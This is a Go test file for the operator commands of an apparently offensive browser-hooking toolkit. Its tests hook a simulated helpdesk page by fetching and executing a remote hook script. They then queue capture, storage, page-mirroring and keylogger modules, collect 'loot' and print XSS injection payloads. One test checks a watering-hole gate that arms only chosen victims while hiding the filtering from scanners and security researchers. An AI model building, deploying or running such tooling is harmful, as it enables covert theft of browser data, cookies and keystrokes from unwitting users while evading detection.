package main

// The toolkit end: the operator commands as an operator drives them, against a real
// listener and a real hook running in node. Verifies the control surface, not the
// channel (pkg/browserhook covers that).
import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"internal/sync-mesh/pkg/browserhook"
)

func TestHookToolkitDrivesARealHook(t *testing.T) {
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not on PATH")
	}
	t.Setenv("MESH_PSK", "toolkit-test-psk-123456")

	// No listener yet: every subcommand must say so rather than panic on a nil.
	for _, sub := range [][]string{{"list"}, {"task", "x", "capture"}, {"loot", "x"}, {"payload"}, {"blob", "x"}, {"stop"}} {
		if _, err := runHookOp(sub); err == nil {
			t.Errorf("hook %v succeeded with no listener running", sub)
		}
	}
	if out, err := runHookOp([]string{"status"}); err != nil || !strings.Contains(out, "not running") {
		t.Errorf("status without a listener = %q %v", out, err)
	}
	// Usage, not a crash, for a bare command and an unknown subcommand.
	if out, _ := runHookOp(nil); !strings.Contains(out, "Usage") {
		t.Error("a bare `hook` printed no usage")
	}
	if _, err := runHookOp([]string{"frobnicate"}); err == nil {
		t.Error("an unknown subcommand was accepted")
	}
	// A victim-facing listener must refuse to come up without an explicit address.
	if _, err := runHookOp([]string{"start"}); err == nil || !strings.Contains(err.Error(), "--listen") {
		t.Errorf("start without --listen = %v, want it to insist on an explicit bind address", err)
	}

	out, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0", "--interval", "300", "--jitter", "10"})
	if err != nil {
		t.Fatal(err)
	}
	defer runHookOp([]string{"stop"})
	for _, want := range []string{"hook listener on", "hook payload", "beacon", "Drop-in", "Rest-gaps", "HttpOnly"} {
		if !strings.Contains(out, want) {
			t.Errorf("start output is missing %q", want)
		}
	}
	// Loopback must NOT trigger the exposure warning; the warning is for the case
	// that actually matters.
	if strings.Contains(out, "is not loopback") {
		t.Error("a loopback bind produced the network-exposure warning")
	}
	if _, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0"}); err == nil {
		t.Error("a second listener started while one was running")
	}

	l, err := hookRunning()
	if err != nil {
		t.Fatal(err)
	}
	base := "http://" + l.Addr()

	// Drive a real hook.
	script := `
globalThis.window = globalThis;
globalThis.location = { origin: 'https://helpdesk.test', href: 'https://helpdesk.test/t/9' };
Object.defineProperty(globalThis, 'navigator', { value: { userAgent: 'Toolkit/1.0' }, configurable: true });
const st = () => { const m = new Map(); return { get length(){return m.size;}, key: i=>[...m.keys()][i],
  getItem: k=>m.get(k)??null, setItem:(k,v)=>m.set(k,String(v)), removeItem:k=>m.delete(k) }; };
globalThis.localStorage = st(); globalThis.sessionStorage = st();
globalThis.document = { cookie:'sid=zz', title:'T', referrer:'',
  documentElement:{ outerHTML:'<html><body>toolkit-marker</body></html>' },
  querySelector:()=>null, createElement:()=>({style:{}}), body:{appendChild(){}} };
globalThis.addEventListener = () => {};
(async () => { new Function(await (await fetch(HOOK)).text())();
  setTimeout(()=>process.exit(0), 20000); })();
`
	script = strings.Replace(script, "HOOK", "'"+base+l.Paths().Hook+"'", 1)
	f := filepath.Join(t.TempDir(), "h.js")
	os.WriteFile(f, []byte(script), 0o600)
	cmd := exec.Command(node, f)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { cmd.Process.Kill(); cmd.Process.Wait() }()

	deadline := time.Now().Add(10 * time.Second)
	for time.Now().Before(deadline) && len(l.Sessions()) == 0 {
		time.Sleep(50 * time.Millisecond)
	}
	if len(l.Sessions()) == 0 {
		t.Fatal("no browser hooked")
	}
	sid := l.Sessions()[0].ID

	// list / status must now show it.
	if out, _ := runHookOp([]string{"list"}); !strings.Contains(out, "helpdesk.test") || !strings.Contains(out, "alive") {
		t.Errorf("list does not show the hooked browser: %s", out)
	}
	if out, _ := runHookOp([]string{"status"}); !strings.Contains(out, "1 hooked") {
		t.Errorf("status does not count the hooked browser: %s", out)
	}

	// modules must print every module WITH its limit — the honesty contract.
	mods, _ := runHookOp([]string{"modules"})
	for _, want := range []string{"capture", "mirror", "HttpOnly", "Same-Origin", "html2canvas"} {
		if !strings.Contains(mods, want) {
			t.Errorf("`hook modules` is missing %q", want)
		}
	}

	// task -> loot, by session PREFIX the way `use` takes a peer prefix.
	if _, err := runHookOp([]string{"task", sid[:6], "capture"}); err != nil {
		t.Fatal(err)
	}
	if _, err := runHookOp([]string{"task", sid[:6], "nope"}); err == nil {
		t.Error("an unknown module was queued")
	}
	deadline = time.Now().Add(10 * time.Second)
	for time.Now().Before(deadline) {
		out, _ := runHookOp([]string{"list"})
		if strings.Contains(out, "0 queued") {
			break
		}
		time.Sleep(100 * time.Millisecond)
	}
	loot, err := runHookOp([]string{"loot", sid[:6]})
	if err != nil || !strings.Contains(loot, "capture") {
		t.Fatalf("loot = %q %v", loot, err)
	}
	raw, err := runHookOp([]string{"loot", sid[:6], "--json"})
	if err != nil || !strings.Contains(raw, "toolkit-marker") {
		t.Errorf("--json did not return the full payload: %v", err)
	}

	// payload / --xss
	pl, _ := runHookOp([]string{"payload"})
	if !strings.Contains(pl, "<script src=") {
		t.Errorf("payload printed no drop-in tag: %s", pl)
	}
	xss, _ := runHookOp([]string{"payload", "--xss"})
	for _, want := range []string{"Attribute breakout", "javascript:", "Blind-XSS note", "GENERATOR"} {
		if !strings.Contains(xss, want) {
			t.Errorf("`hook payload --xss` is missing %q", want)
		}
	}

	// blob: empty with nothing queued, marker-bracketed once something is.
	if out, _ := runHookOp([]string{"blob", sid[:6]}); !strings.Contains(out, "nothing queued") {
		t.Errorf("blob with an empty queue = %q", out)
	}
	runHookOp([]string{"task", sid[:6], "storage"})
	if out, err := runHookOp([]string{"blob", sid[:6]}); err != nil || !strings.Contains(out, "Sealed task blob") {
		t.Errorf("blob with a queued task = %q %v", out, err)
	}

	if out, err := runHookOp([]string{"stop"}); err != nil || !strings.Contains(out, "stopped") {
		t.Errorf("stop = %q %v", out, err)
	}
	if _, err := runHookOp([]string{"list"}); err == nil {
		t.Error("list worked after stop")
	}
}

// Without a PSK the channel cannot be sealed and the paths cannot be derived, so
// start must refuse rather than fall back to something unsealed.
func TestHookStartRefusesWithoutPSK(t *testing.T) {
	t.Setenv("MESH_PSK", "")
	_, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0"})
	if err == nil {
		t.Fatal("the listener started without a PSK")
	}
	if !strings.Contains(err.Error(), "MESH_PSK") {
		t.Errorf("the error does not name MESH_PSK: %v", err)
	}
}

// The question "how much privilege does this need" has to be answerable from the
// tool itself, not only from a wiki page — so `hook start` states the environment
// requirements, and calls out a privileged port because that is the one case where
// the answer changes.
func TestHookStartStatesItsEnvironmentRequirements(t *testing.T) {
	t.Setenv("MESH_PSK", "env-requirements-psk")
	out, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0"})
	if err != nil {
		t.Fatal(err)
	}
	defer runHookOp([]string{"stop"})

	for _, want := range []string{
		"What the victim's browser must provide",
		"no prompt",       // no permission-gated API is touched
		"No HTTPS needed", // the ChaCha fallback
		"mixed content",   // …but an https page will not load an http script
	} {
		if !strings.Contains(out, want) {
			t.Errorf("start output does not state %q", want)
		}
	}
	// A high port must NOT raise the privileged-bind warning. (The rest-gaps text
	// mentions privileged ports too, so the WARNING LINE is what is checked.)
	if strings.Contains(out, "is privileged") {
		t.Errorf("an ephemeral port raised the privileged-bind warning:\n%s", out)
	}
	// And the URLs the operator copies must carry the port that was actually bound,
	// not the ":0" that was requested — printing a dead link is as bad as sending
	// the payload to one.
	if strings.Contains(out, ":0/") {
		t.Errorf("start printed an unresolved ephemeral port:\n%s", out)
	}
	if l, err := hookRunning(); err == nil && !strings.Contains(out, l.Addr()) {
		t.Errorf("start output does not contain the bound address %s:\n%s", l.Addr(), out)
	}
	runHookOp([]string{"stop"})

	// A privileged port must be flagged, with the remedy. Binding it will usually
	// fail without root, which is itself the point — so only the message is checked,
	// via the same helper the output uses.
	if p := portOf("0.0.0.0:443"); p != 443 {
		t.Errorf("portOf = %d, want 443", p)
	}
	if p := portOf("not-a-host-port"); p != 0 {
		t.Errorf("portOf on garbage = %d, want 0 (claim nothing)", p)
	}
	if !isLoopbackHostPort("127.0.0.1:8099") || !isLoopbackHostPort("localhost:1") || isLoopbackHostPort("0.0.0.0:8099") {
		t.Error("loopback detection is wrong, so the exposure warning would fire in the wrong cases")
	}
}

// The web console has its OWN dispatch in graph.go (/api/exec), separate from the
// REPL's switch. A command added to the REPL, cmdhelp and commandRegistry but not
// there is advertised in the ⌘ palette and fails when clicked — the four-surface
// drift CLAUDE.md warns about. This was found by trying to drive `hook` from the
// console, so it is pinned.
func TestHookIsWiredIntoTheWebAPIDispatch(t *testing.T) {
	src, err := os.ReadFile("graph.go")
	if err != nil {
		t.Fatal(err)
	}
	s := string(src)
	if !strings.Contains(s, `case "hook":`) {
		t.Error("/api/exec has no `hook` case — the ⌘ Commands palette advertises it and it would fail")
	}
	if !strings.Contains(s, "runHookOp(parts[1:])") {
		t.Error("/api/exec does not call runHookOp, so the web console cannot drive the toolkit")
	}
	// The sibling operator-local services are the reference: if one of them is wired
	// and `hook` is not, the surfaces have drifted again.
	for _, sibling := range []string{`case "lots":`, `case "teams":`} {
		if !strings.Contains(s, sibling) {
			t.Errorf("reference case %s is gone; this test's premise no longer holds", sibling)
		}
	}
}

// Operator-local services colour for a TERMINAL (tui.*). The web console renders
// text and applies its own colouring in renderCommandOutput(), so raw escapes arrive
// as literal "[90m" noise in the operator's browser. `lots` had been doing that all
// along; it was caught by screenshotting `hook start`.
func TestWebAPIStripsTerminalColourFromOperatorServiceOutput(t *testing.T) {
	coloured := "\x1b[90m•\x1b[0m hello \x1b[32mworld\x1b[0m"
	if got := webText(coloured); got != "• hello world" {
		t.Errorf("webText(%q) = %q, want the escapes removed", coloured, got)
	}
	// It must not touch the text itself — the console parses some of these outputs.
	for _, s := range []string{"", "plain", "a: b", "✓ done", "100%"} {
		if webText(s) != s {
			t.Errorf("webText rewrote %q to %q", s, webText(s))
		}
	}

	// And the dispatch must actually use it, or the helper is decoration.
	src, err := os.ReadFile("graph.go")
	if err != nil {
		t.Fatal(err)
	}
	s := string(src)
	if strings.Contains(s, `"output": out, "type": "text"`) {
		t.Error("a /api/exec text response still returns un-stripped output")
	}
	if !strings.Contains(s, "webText(out)") {
		t.Error("the /api/exec text responses do not go through webText")
	}
}

// The card reads JSON, so the shape of that JSON is a contract. These assert what the
// card actually consumes — a renamed field would silently empty a pane.
func TestHookStateAPIShape(t *testing.T) {
	t.Setenv("MESH_PSK", "state-api-psk-123456")

	// Down: the card must still get its module catalogue and rest-gaps, because it shows
	// them before anything is running.
	rec := httptest.NewRecorder()
	handleHookState(rec, httptest.NewRequest("GET", "/api/hook/state", nil))
	var st map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &st); err != nil {
		t.Fatalf("not JSON: %v (%s)", err, rec.Body)
	}
	if st["running"] != false {
		t.Errorf("running = %v with no listener", st["running"])
	}
	mods, _ := st["modules"].([]any)
	if len(mods) < 5 {
		t.Errorf("only %d modules reported while down; the card shows them before start", len(mods))
	}
	for _, m := range mods {
		mm := m.(map[string]any)
		if mm["limit"] == "" || mm["limit"] == nil {
			t.Errorf("module %v reported without its honest limit", mm["name"])
		}
	}
	if gaps, _ := st["rest_gaps"].([]any); len(gaps) < 5 {
		t.Errorf("only %d rest-gaps reported", len(gaps))
	}
	// Sessions must be an empty ARRAY, not null: the card iterates it.
	if _, ok := st["sessions"].([]any); !ok {
		t.Errorf("sessions is %T, want an array — the card iterates it", st["sessions"])
	}

	// Up: the URLs the card copies must be present and resolved.
	if _, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0"}); err != nil {
		t.Fatal(err)
	}
	defer runHookOp([]string{"stop"})
	rec = httptest.NewRecorder()
	handleHookState(rec, httptest.NewRequest("GET", "/api/hook/state", nil))
	st = nil
	json.Unmarshal(rec.Body.Bytes(), &st)
	if st["running"] != true {
		t.Fatal("running is false after start")
	}
	for _, k := range []string{"addr", "hook_url", "beacon_url", "snippet"} {
		if s, _ := st[k].(string); s == "" {
			t.Errorf("%s is empty while running", k)
		}
	}
	if s, _ := st["hook_url"].(string); strings.Contains(s, ":0/") {
		t.Errorf("hook_url carries an unresolved ephemeral port: %s", s)
	}
	if s, _ := st["snippet"].(string); !strings.HasPrefix(s, "<script src=") {
		t.Errorf("snippet = %q, want a drop-in script tag", s)
	}
	// The injection catalogue travels with the state so the card needs no second call.
	if ps, _ := st["payloads"].([]any); len(ps) < 8 {
		t.Errorf("only %d payload contexts in the state response", len(ps))
	}
}

// Every mutating endpoint must go through runHookOp, so the card cannot acquire
// behaviour the REPL lacks — the unknown-module refusal in particular.
func TestHookTaskAPIRefusesWhatTheREPLRefuses(t *testing.T) {
	t.Setenv("MESH_PSK", "task-api-psk-123456")
	if _, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0"}); err != nil {
		t.Fatal(err)
	}
	defer runHookOp([]string{"stop"})

	post := func(body string) map[string]string {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest("POST", "/api/hook/task", strings.NewReader(body))
		handleHookTask(rec, req)
		var out map[string]string
		json.Unmarshal(rec.Body.Bytes(), &out)
		return out
	}
	// No such session.
	if out := post(`{"session":"deadbeef","module":"capture"}`); out["error"] == "" {
		t.Error("tasking a non-existent session succeeded")
	}
	// No such module — refused by name, not by the browser a beacon interval later.
	if out := post(`{"session":"deadbeef","module":"rm -rf"}`); !strings.Contains(out["error"], "unknown module") {
		t.Errorf("an unknown module gave %q, want an unknown-module error", out["error"])
	}
	// Wrong method must not be a 200 with an empty body.
	rec := httptest.NewRecorder()
	handleHookTask(rec, httptest.NewRequest("GET", "/api/hook/task", nil))
	if rec.Code == 200 {
		t.Error("GET /api/hook/task returned 200")
	}

	// Loot for an unknown session is an error, not an empty success the card would
	// render as "nothing came back yet".
	rec = httptest.NewRecorder()
	handleHookLoot(rec, httptest.NewRequest("GET", "/api/hook/loot?session=nope", nil))
	var lo map[string]any
	json.Unmarshal(rec.Body.Bytes(), &lo)
	if lo["error"] == nil {
		t.Errorf("loot for an unknown session returned %v", lo)
	}
}

// The activity feed is the sequence a roster cannot show, so what it records is part of
// the contract: hooking, dispatch, result and failure must each produce a line, and the
// ring must be bounded.
func TestHookActivityFeedRecordsTheSequence(t *testing.T) {
	l, err := browserhook.NewListener("feed-psk-0123456789", browserhook.Options{BeaconURL: "http://x/b"})
	if err != nil {
		t.Fatal(err)
	}
	if evs := l.Events(); len(evs) != 0 {
		t.Errorf("a fresh listener already has %d events", len(evs))
	}

	// A dispatch logs, and names the module and its argument — "dispatched mirror" with
	// no path is not enough to read later.
	l.ForceSessionForTest("sess-aaaa-bbbb")
	if _, err := l.Task("sess-aaaa", "mirror", "/admin/vault"); err != nil {
		t.Fatal(err)
	}
	evs := l.Events()
	if len(evs) != 1 {
		t.Fatalf("a dispatch produced %d events", len(evs))
	}
	if evs[0].Kind != "task" || !strings.Contains(evs[0].Text, "mirror") || !strings.Contains(evs[0].Text, "/admin/vault") {
		t.Errorf("the dispatch line is %+v; it should name the module AND its argument", evs[0])
	}
	if evs[0].Session == "" {
		t.Error("the event does not say which session it belongs to")
	}

	// Clear empties the feed and must NOT touch the loot: conflating the two would make
	// a Clear button destructive.
	l.ClearEvents()
	if len(l.Events()) != 0 {
		t.Error("ClearEvents left events behind")
	}

	// Bounded: a chatty keylogger over a long engagement must not grow it without limit.
	for i := 0; i < 400; i++ {
		l.Task("sess-aaaa", "keys", "")
	}
	if n := len(l.Events()); n > 300 {
		t.Errorf("the feed grew to %d entries; it must be bounded", n)
	}
}

// The UA-derived label is a convenience, and it must stay honest about the cases it
// cannot read — a hook can claim any user agent.
func TestSessionDescribeIsAHeuristicThatDegradesGracefully(t *testing.T) {
	cases := map[string]string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131 Safari/537.36": "Chrome / Windows 10/11",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605 Version/17 Safari/605": "Safari / macOS",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131 Safari/537.36":           "Chrome / Linux",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131 Edg/131":       "Edge / Windows 10/11",
		"Mozilla/5.0 (Android 14; Mobile) Gecko/20100101 Firefox/131.0":                         "Firefox / Android",
		"":                            "unknown / unknown",
		"definitely not a user agent": "unknown / unknown",
	}
	for ua, want := range cases {
		s := browserhook.SessionForTest(ua)
		if got := s.Describe(); got != want {
			t.Errorf("Describe(%.40q) = %q, want %q", ua, got, want)
		}
	}
}

// TestHookTargetGateThroughTheOperatorPath drives the watering-hole gate the way an
// operator does — `hook target` with flags, then a real HTTP fetch of the hook URL — rather
// than calling Match() directly. That middle layer is where the mistakes live: the flags
// have to reach the listener, the listener has to apply them to a real request, and the
// funnel has to count what happened.
//
// It also pins the asymmetry that makes the gate worth having: the withheld response must
// be indistinguishable from an armed one except for its body.
func TestHookTargetGateThroughTheOperatorPath(t *testing.T) {
	t.Setenv("MESH_PSK", "gate-operator-path-psk-0123456789")

	if _, err := runHookOp([]string{"start", "--listen", "127.0.0.1:0", "--interval", "400"}); err != nil {
		t.Fatal(err)
	}
	defer runHookOp([]string{"stop"})
	l, err := hookRunning()
	if err != nil {
		t.Fatal(err)
	}
	hookURL := "http://" + l.Addr() + l.Paths().Hook

	// With no gate, `hook target` must SAY that everything is armed — for a watering hole
	// that is the setting that burns the payload into a sandbox.
	out, err := runHookOp([]string{"target"})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"No gate", "EVERY visitor"} {
		if !strings.Contains(out, want) {
			t.Errorf("the no-gate readout does not mention %q:\n%s", want, out)
		}
	}

	// A gate keyed on language and referer ORIGIN. The origin, not a path: a hook script is
	// a cross-origin subresource and the default referrer policy strips the path — which is
	// how this test's own demo first withheld its own victim.
	if _, err := runHookOp([]string{"target", "--lang", "de", "--referer", `^http://news\.test/`}); err != nil {
		t.Fatal(err)
	}
	out, _ = runHookOp([]string{"target"})
	for _, want := range []string{"ORIGIN ONLY", "flattened by privacy-hardened browsers"} {
		if !strings.Contains(out, want) {
			t.Errorf("the gate readout does not carry the caveat %q:\n%s", want, out)
		}
	}

	get := func(lang, referer string) (int, int, http.Header) {
		t.Helper()
		req, _ := http.NewRequest(http.MethodGet, hookURL, nil)
		if lang != "" {
			req.Header.Set("Accept-Language", lang)
		}
		if referer != "" {
			req.Header.Set("Referer", referer)
		}
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, len(b), resp.Header
	}

	// A scanner: no referer, wrong language.
	sc, sn, sh := get("en-US", "")
	// The target: German, arriving from the compromised site's origin.
	tc, tn, th := get("de-DE,de;q=0.9", "http://news.test/")

	if tn == 0 {
		t.Fatal("the target-shaped request was withheld; the gate is refusing what it should arm")
	}
	if sn != 0 {
		t.Errorf("the scanner-shaped request received %d bytes; it must get an empty body", sn)
	}
	if sc != tc {
		t.Errorf("withheld status %d vs armed %d — a different status tells a researcher they "+
			"were filtered, which is the one thing the gate must not reveal", sc, tc)
	}
	if sh.Get("Content-Type") != th.Get("Content-Type") {
		t.Errorf("content type differs: withheld %q vs armed %q",
			sh.Get("Content-Type"), th.Get("Content-Type"))
	}

	// The funnel has to be able to tell "nobody visited" from "everybody was filtered".
	out, _ = runHookOp([]string{"target"})
	if !strings.Contains(out, "1 armed") || !strings.Contains(out, "1 withheld") {
		t.Errorf("the funnel does not report 1 armed / 1 withheld:\n%s", out)
	}
	if !strings.Contains(out, "language did not match") {
		t.Errorf("the funnel does not record WHY a visitor was withheld:\n%s", out)
	}

	// --max is the blast-radius limit, and it must be reported as such.
	if _, err := runHookOp([]string{"target", "--max", "1"}); err != nil {
		t.Fatal(err)
	}
	out, _ = runHookOp([]string{"target"})
	if !strings.Contains(out, "blast-radius") {
		t.Errorf("--max is not described as a blast-radius limit:\n%s", out)
	}

	// And a mistyped rule must refuse rather than silently arming everyone.
	if _, err := runHookOp([]string{"target", "--ip", "10.0.0.0/33"}); err == nil {
		t.Error("a malformed CIDR was accepted; a filter that silently becomes match-everything " +
			"is the worst failure this code can have")
	}
	if _, err := runHookOp([]string{"target", "--clear"}); err != nil {
		t.Fatal(err)
	}
	out, _ = runHookOp([]string{"target"})
	if !strings.Contains(out, "No gate") {
		t.Errorf("--clear did not clear the gate:\n%s", out)
	}
}
